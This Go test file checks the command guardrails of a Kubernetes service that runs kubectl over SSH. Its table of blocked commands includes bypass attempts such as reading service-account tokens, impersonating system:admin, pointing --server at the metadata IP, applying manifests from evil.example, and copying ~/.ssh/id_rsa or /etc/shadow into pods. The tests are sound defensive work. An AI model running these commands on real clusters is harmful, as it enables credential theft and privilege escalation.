package k8s

import (
	"context"
	"strings"
	"testing"
)

type fakeSSHRunner struct {
	lastHost string
	lastCmd  string
	handler  func(hostID, command string) (string, error)
}

func (f *fakeSSHRunner) RunRemoteCommand(_ context.Context, hostID, command string) (string, string, error) {
	f.lastHost = hostID
	f.lastCmd = command
	if f.handler != nil {
		out, err := f.handler(hostID, command)
		return out, "", err
	}
	return "", "", nil
}

func TestSSHTransportNodesAndCreateNamespace(t *testing.T) {
	runner := &fakeSSHRunner{
		handler: func(hostID, command string) (string, error) {
			switch {
			case strings.Contains(command, "'get' 'nodes' '-o' 'json'"):
				return `{"items":[{"metadata":{"name":"k8s-prod-master-1","labels":{"node-role.kubernetes.io/control-plane":""},"creationTimestamp":"2026-01-01T00:00:00Z"},"status":{"conditions":[{"type":"Ready","status":"True"}],"addresses":[{"type":"InternalIP","address":"10.1.0.5"}],"nodeInfo":{"kubeletVersion":"v1.36.7","osImage":"Ubuntu 26.04.1 LTS","kernelVersion":"7.0.0","containerRuntimeVersion":"containerd://2.2.2"}}}]}`, nil
			case strings.Contains(command, "'create' 'namespace' 'sandbox'"):
				return "namespace/sandbox created\n", nil
			case strings.Contains(command, "'label' 'namespace' 'sandbox'"):
				return "namespace/sandbox labeled\n", nil
			default:
				return "ok\n", nil
			}
		},
	}

	svc := NewService()
	svc.SetSSHRunner(runner, func(hostID string) (string, bool) {
		if hostID == "ssh-k8s-node-1" {
			return "k8s-prod-master-1", true
		}
		return "", false
	})

	if err := svc.SetTransportSSH("unknown-host"); err == nil {
		t.Fatal("expected error for unknown SSH host")
	}
	if err := svc.SetTransportSSH("ssh-k8s-node-1"); err != nil {
		t.Fatalf("SetTransportSSH failed: %v", err)
	}

	mode, hostID, hostName := svc.Transport()
	if mode != "ssh" || hostID != "ssh-k8s-node-1" || hostName != "k8s-prod-master-1" {
		t.Fatalf("unexpected transport: %s %s %s", mode, hostID, hostName)
	}

	nodes, err := svc.Nodes(context.Background(), "")
	if err != nil {
		t.Fatalf("Nodes failed: %v", err)
	}
	if len(nodes) != 1 || nodes[0].Name != "k8s-prod-master-1" || nodes[0].Status != "Ready" || nodes[0].InternalIP != "10.1.0.5" {
		t.Fatalf("unexpected nodes: %+v", nodes)
	}

	out, err := svc.CreateNamespace(context.Background(), "sandbox", map[string]string{"purpose": "testing"})
	if err != nil {
		t.Fatalf("CreateNamespace failed: %v", err)
	}
	if !strings.Contains(out, "sandbox") {
		t.Fatalf("expected namespace output, got %q", out)
	}

	// Verify WithSSHHost does not mutate global local transport
	if err := svc.SetTransportSSH(""); err != nil {
		t.Fatalf("reset to local failed: %v", err)
	}
	scoped := svc.WithSSHHost("ssh-k8s-node-1")
	if m, _, _ := svc.Transport(); m != "local" {
		t.Fatalf("expected global transport local, got %s", m)
	}
	if m, id, _ := scoped.Transport(); m != "ssh" || id != "ssh-k8s-node-1" {
		t.Fatalf("expected scoped transport ssh, got %s %s", m, id)
	}
}

func TestRunCommandGuardrails(t *testing.T) {
	runner := &fakeSSHRunner{
		handler: func(hostID, command string) (string, error) {
			return "pod/test-nginx created\n", nil
		},
	}
	svc := NewService()
	svc.SetSSHRunner(runner, func(hostID string) (string, bool) { return "k8s-prod-master-1", true })
	_ = svc.SetTransportSSH("ssh-k8s-node-1")

	// Allowed in sandbox
	res, err := svc.RunCommand(context.Background(), "kubectl get pods -n sandbox", "sandbox")
	if err != nil || !res.OK {
		t.Fatalf("expected allowed command to succeed, err=%v res=%+v", err, res)
	}
	if runner.lastHost != "ssh-k8s-node-1" || !strings.Contains(runner.lastCmd, "kubectl 'get' 'pods' '-n' 'sandbox'") {
		t.Fatalf("unexpected ssh command: host=%s cmd=%s", runner.lastHost, runner.lastCmd)
	}

	// Blocked: secrets
	if _, err := svc.RunCommand(context.Background(), "get secrets -n sandbox", "sandbox"); err == nil {
		t.Fatal("expected secrets access to be blocked")
	}

	// Blocked: mutating default protected system namespace "default"
	if _, err := svc.RunCommand(context.Background(), "delete pod api-123 -n default", "sandbox"); err == nil {
		t.Fatal("expected delete in default protected namespace 'default' to be blocked")
	}

	// Allowed by default: non-system namespace "prod" unless explicitly configured
	if _, err := svc.RunCommand(context.Background(), "delete pod api-123 -n prod", "sandbox"); err != nil {
		t.Fatalf("expected non-system namespace 'prod' to be allowed when not configured as protected, got err=%v", err)
	}

	// Blocked: mutating user-configured protected namespace "prod"
	if _, err := svc.RunCommandWithProtected(context.Background(), "delete pod api-123 -n prod", "sandbox", []string{"prod"}); err == nil {
		t.Fatal("expected delete in configured protected namespace 'prod' to be blocked")
	}

	// Blocked: deleting protected system namespace
	if _, err := svc.RunCommand(context.Background(), "delete namespace kube-system", "sandbox"); err == nil {
		t.Fatal("expected deleting kube-system to be blocked")
	}
}

func TestRunCommandGuardrailBypasses(t *testing.T) {
	runner := &fakeSSHRunner{
		handler: func(hostID, command string) (string, error) {
			return "ok\n", nil
		},
	}
	svc := NewService()
	svc.SetSSHRunner(runner, func(hostID string) (string, bool) { return "k8s-prod-master-1", true })
	_ = svc.SetTransportSSH("ssh-k8s-node-1")

	tests := []struct {
		name      string
		cmd       string
		defaultNS string
		extraProt []string
		wantBlock bool
	}{
		// --raw bypasses
		{
			name:      "get --raw secrets blocked",
			cmd:       "get --raw /api/v1/namespaces/default/secrets",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --raw= pods blocked",
			cmd:       "get --raw=/api/v1/pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		// Secret resource obfuscation & path bypasses
		{
			name:      "get secret.v1 blocked",
			cmd:       "get secret.v1 -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get cm,secrets.v1 blocked",
			cmd:       "get cm,secrets.v1 -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get secrets.v1.core blocked",
			cmd:       "get secrets.v1.core -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get secret/my-sec blocked",
			cmd:       "get cm,secret/my-sec -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "secret path after double dash blocked",
			cmd:       "exec -n sandbox pod-1 -- cat /var/run/secrets/kubernetes.io/serviceaccount/token",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "literal secret after double dash blocked",
			cmd:       "exec -n sandbox pod-1 -- echo secret",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "url path /secret blocked",
			cmd:       "get /api/v1/secret -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "flag value with secret kind blocked",
			cmd:       "get events -n sandbox --field-selector=involvedObject.kind=Secret",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "non-secret pod name containing secret substring allowed",
			cmd:       "describe pod/secret-rotator -n sandbox",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// Namespace flag parsing bypasses
		{
			name:      "exec in protected namespace blocked",
			cmd:       "exec -n kube-system pod-1 -- sh",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "exec in sandbox allowed",
			cmd:       "exec -n sandbox pod-1 -- ls -A",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "attached -nkube-system blocked",
			cmd:       "delete pod x -nkube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "last namespace flag wins (sandbox then kube-system) blocked",
			cmd:       "delete pod x -n sandbox -n kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "namespace flag before verb blocked",
			cmd:       "-n kube-system delete pod x",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "namespace flag with equals blocked",
			cmd:       "delete pod x --namespace=kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "short namespace flag with equals blocked",
			cmd:       "delete pod x -n=default",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "global context flag before mutating verb blocked on protected ns",
			cmd:       "--context prod-cluster -n kube-system delete pod x",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "trailing -n without value blocked",
			cmd:       "get pods -n",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		// All-namespaces and empty default namespace on mutating verbs
		{
			name:      "delete pods --all-namespaces blocked",
			cmd:       "delete pods --all-namespaces",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete pods --all-namespaces=true blocked",
			cmd:       "delete pods --all-namespaces=true",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete pods -A blocked",
			cmd:       "delete pods -A",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get pods -A allowed",
			cmd:       "get pods -A",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "delete pod with empty defaultNamespace blocked",
			cmd:       "delete pod x",
			defaultNS: "",
			wantBlock: true,
		},
		{
			name:      "delete pod with explicit empty -n blocked",
			cmd:       "delete pod x -n=",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		// Deleting protected namespaces (slash, comma, and multi-target space-separated)
		{
			name:      "delete ns/kube-system blocked",
			cmd:       "delete ns/kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete namespace/default blocked",
			cmd:       "delete namespace/default",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete namespaces/kube-system blocked",
			cmd:       "delete namespaces/kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete comma-separated ns/sandbox,ns/kube-system blocked",
			cmd:       "delete ns/sandbox,ns/kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns sandbox kube-system blocked",
			cmd:       "delete ns sandbox kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns sandbox with interleaved -n sandbox kube-system blocked",
			cmd:       "delete ns sandbox -n sandbox kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns sandbox allowed when not protected",
			cmd:       "delete ns sandbox",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "delete pod named kube-system in sandbox allowed",
			cmd:       "delete pod kube-system -n sandbox",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// Newly added mutating verbs: cp, debug, autoscale
		{
			name:      "cp in protected namespace blocked",
			cmd:       "cp -n kube-system pod-1:/tmp/a /tmp/b",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp in sandbox allowed",
			cmd:       "cp -n sandbox pod-1:/tmp/a /tmp/b",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "debug in protected namespace blocked",
			cmd:       "debug -n default pod-1 --image=busybox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "debug in sandbox allowed",
			cmd:       "debug -n sandbox pod-1 --image=busybox",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "autoscale in protected namespace blocked",
			cmd:       "autoscale -n kube-system deploy/api --max=5",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "autoscale in sandbox allowed",
			cmd:       "autoscale -n sandbox deploy/api --max=5",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "autoscale in extra protected namespace blocked",
			cmd:       "autoscale -n staging deploy/api --max=5",
			defaultNS: "sandbox",
			extraProt: []string{"staging"},
			wantBlock: true,
		},
		// H2: Protected namespace mutations across non-delete mutating verbs
		{
			name:      "label protected namespace space-separated blocked",
			cmd:       "label -n sandbox namespace kube-system env=evil",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "label protected namespace default blocked",
			cmd:       "label -n sandbox namespace default env=evil",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "label non-protected namespace sandbox allowed",
			cmd:       "label -n sandbox namespace sandbox env=dev",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "patch protected namespace slash form blocked",
			cmd:       "patch -n sandbox ns/kube-system -p '{}'",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "annotate protected namespace slash form blocked",
			cmd:       "annotate -n sandbox namespace/default foo=bar",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "label protected namespace after double dash blocked",
			cmd:       "label -n sandbox -- namespace kube-system env=evil",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "label pod with key=value matching resource name allowed",
			cmd:       "label -n sandbox pod api-1 env=node",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "create protected namespace blocked",
			cmd:       "create -n sandbox namespace kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp from protected namespace blocked",
			cmd:       "cp -n sandbox kube-system/pod-1:/tmp/a /tmp/b",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp within sandbox allowed",
			cmd:       "cp -n sandbox sandbox/pod-1:/tmp/a /tmp/b",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// H2: Cluster-scoped resource mutations & node-level verbs
		{
			name:      "delete clusterrole in sandbox blocked",
			cmd:       "delete -n sandbox clusterrole cluster-admin",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete clusterrolebinding slash form blocked",
			cmd:       "delete -n sandbox clusterrolebinding/cluster-admin",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete crd with api group suffix blocked",
			cmd:       "delete -n sandbox customresourcedefinitions.apiextensions.k8s.io widgets.example.com",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "patch node in sandbox blocked",
			cmd:       "patch -n sandbox node/worker-1 -p '{}'",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete storageclass shortname blocked",
			cmd:       "delete -n sandbox sc/gp3",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete validatingwebhookconfiguration blocked",
			cmd:       "delete -n sandbox validatingwebhookconfiguration my-hook",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete mutatingwebhookconfiguration blocked",
			cmd:       "delete -n sandbox mutatingwebhookconfigurations/my-hook",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete pv blocked",
			cmd:       "delete -n sandbox pv pv-1",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete csidriver blocked",
			cmd:       "delete -n sandbox csidriver ebs.csi.aws.com",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete apiservice blocked",
			cmd:       "delete -n sandbox apiservice v1beta1.metrics.k8s.io",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete priorityclass blocked",
			cmd:       "delete -n sandbox priorityclass high-priority",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cordon node in sandbox blocked",
			cmd:       "cordon -n sandbox node-1",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "uncordon node in sandbox blocked",
			cmd:       "uncordon -n sandbox node-1",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "drain node in sandbox blocked",
			cmd:       "drain -n sandbox node-1",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "taint node in sandbox blocked",
			cmd:       "taint -n sandbox nodes node-1 env=prod:NoSchedule",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get nodes read-only allowed",
			cmd:       "get nodes",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "exec with node word after double dash allowed",
			cmd:       "exec -n sandbox pod-1 -- echo node clusterrole",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "create deployment with --image node allowed",
			cmd:       "create -n sandbox deployment web --image node",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// H2: Blocked sensitive, logging, and manifest global flags
		{
			name:      "get --kubeconfig blocked",
			cmd:       "get --kubeconfig /etc/kubernetes/admin.conf pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --as blocked",
			cmd:       "get --as system:admin pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --as-group blocked",
			cmd:       "get --as-group=system:masters pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --as-uid blocked",
			cmd:       "get --as-uid 0 pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --server blocked",
			cmd:       "get --server http://169.254.169.254 pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get -s attached blocked",
			cmd:       "get -shttp://169.254.169.254 pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --token blocked",
			cmd:       "get --token=abc pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --username blocked",
			cmd:       "get --username admin pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --password blocked",
			cmd:       "get --password pass pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --client-certificate blocked",
			cmd:       "get --client-certificate /tmp/c.crt pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --client-key blocked",
			cmd:       "get --client-key /tmp/c.key pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --certificate-authority blocked",
			cmd:       "get --certificate-authority /tmp/ca.crt pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --log-file= blocked",
			cmd:       "get --log-file=/tmp/x delete pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --log-dir blocked",
			cmd:       "get --log-dir /tmp pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --log-flush-frequency blocked",
			cmd:       "get --log-flush-frequency=1s pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --log-backtrace-at blocked",
			cmd:       "get --log-backtrace-at=file.go:1 pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get --kuberc blocked",
			cmd:       "get --kuberc /tmp/rc pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "apply -f manifest blocked",
			cmd:       "apply -n sandbox -f https://evil.example/pod.yaml",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "apply --filename= manifest blocked",
			cmd:       "apply -n sandbox --filename=https://evil.example/pod.yaml",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "apply -f attached blocked",
			cmd:       "apply -n sandbox -fpod.yaml",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete -k kustomize blocked",
			cmd:       "delete -n sandbox -k ./manifests",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete --kustomize blocked",
			cmd:       "delete -n sandbox --kustomize ./manifests",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "unknown long flag before verb fails closed",
			cmd:       "--unknown-global delete pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "unknown short flag before verb fails closed",
			cmd:       "-x get pods",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		// H2: Strict verb allowlist
		{
			name:      "config view blocked",
			cmd:       "config view",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "alpha verb blocked",
			cmd:       "alpha foo",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "arbitrary plugin verb blocked",
			cmd:       "my-plugin",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "edit interactive verb blocked",
			cmd:       "edit deploy api -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "certificate verb blocked",
			cmd:       "certificate approve csr-1",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		// H2: Clustered short flag containing A
		{
			name:      "delete pods -iA blocked",
			cmd:       "delete pods -iA -n sandbox",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "get pods -oA blocked",
			cmd:       "get pods -oA",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "exec with -it and ls -A allowed",
			cmd:       "exec -n sandbox -it pod-1 -- ls -A",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "attached namespace with uppercase A allowed",
			cmd:       "get pods -nTeamA",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// Namespace selector / --all bypasses
		{
			name:      "delete ns --all blocked",
			cmd:       "kubectl -n sandbox delete ns --all",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns --all=true blocked",
			cmd:       "kubectl -n sandbox delete ns --all=true",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns -l env=prod blocked",
			cmd:       "kubectl delete ns -l env=prod",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns -lenv=prod blocked",
			cmd:       "kubectl -n sandbox delete ns -lenv=prod",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete -l env=prod ns blocked",
			cmd:       "kubectl -n sandbox delete -l env=prod ns",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns --selector=env=prod blocked",
			cmd:       "kubectl -n sandbox delete ns --selector=env=prod",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns --field-selector metadata.name=kube-system blocked",
			cmd:       "kubectl -n sandbox delete ns --field-selector metadata.name=kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns --field-selector=metadata.name=kube-system blocked",
			cmd:       "kubectl -n sandbox delete ns --field-selector=metadata.name=kube-system",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete ns -A blocked",
			cmd:       "kubectl -n sandbox delete ns -A",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "label namespace --selector blocked",
			cmd:       "kubectl -n sandbox label namespace --selector env=prod team=x",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "delete pod -l app=web in sandbox allowed",
			cmd:       "kubectl -n sandbox delete pod -l app=web",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		{
			name:      "delete all --all in sandbox allowed",
			cmd:       "kubectl -n sandbox delete all --all",
			defaultNS: "sandbox",
			wantBlock: false,
		},
		// kubectl cp protected local/jump-host paths
		{
			name:      "cp ~/.ssh/id_rsa blocked",
			cmd:       "kubectl cp ~/.ssh/id_rsa sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp .zenit-ops path blocked",
			cmd:       "kubectl cp /home/ops/.zenit-ops/config.json sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp .gnupg path blocked",
			cmd:       "kubectl cp ~/.gnupg/secring.gpg sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp /etc/shadow blocked",
			cmd:       "kubectl cp /etc/shadow sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp /proc path blocked",
			cmd:       "kubectl cp /proc/self/environ sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp relative traversal to /etc/shadow blocked",
			cmd:       "kubectl cp ../../../etc/shadow sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp pod to local ~/.ssh blocked",
			cmd:       "kubectl cp sandbox/pod:/tmp/a ~/.ssh/authorized_keys",
			defaultNS: "sandbox",
			wantBlock: true,
		},
		{
			name:      "cp /tmp/a to sandbox pod allowed",
			cmd:       "kubectl cp /tmp/a sandbox/pod:/tmp/",
			defaultNS: "sandbox",
			wantBlock: false,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res, err := svc.RunCommandWithProtected(context.Background(), tc.cmd, tc.defaultNS, tc.extraProt)
			if tc.wantBlock && err == nil {
				t.Fatalf("expected command %q (defaultNS=%q) to be blocked, got res=%+v", tc.cmd, tc.defaultNS, res)
			}
			if !tc.wantBlock && err != nil {
				t.Fatalf("expected command %q (defaultNS=%q) to be allowed, got err=%v", tc.cmd, tc.defaultNS, err)
			}
		})
	}
}

func TestRunKubectlOverSSHArgLimit(t *testing.T) {
	svc := NewService()
	runner := &fakeSSHRunner{}
	args := make([]string, 257)
	for i := range args {
		args[i] = "pod"
	}
	if _, err := svc.runKubectlOverSSH(context.Background(), runner, "host-1", args...); err == nil {
		t.Fatalf("expected error when passing >256 args to runKubectlOverSSH")
	} else if !strings.Contains(err.Error(), "too many kubectl arguments") {
		t.Fatalf("unexpected error: %v", err)
	}
	if runner.lastCmd != "" {
		t.Fatalf("expected no remote command executed, got %q", runner.lastCmd)
	}
}
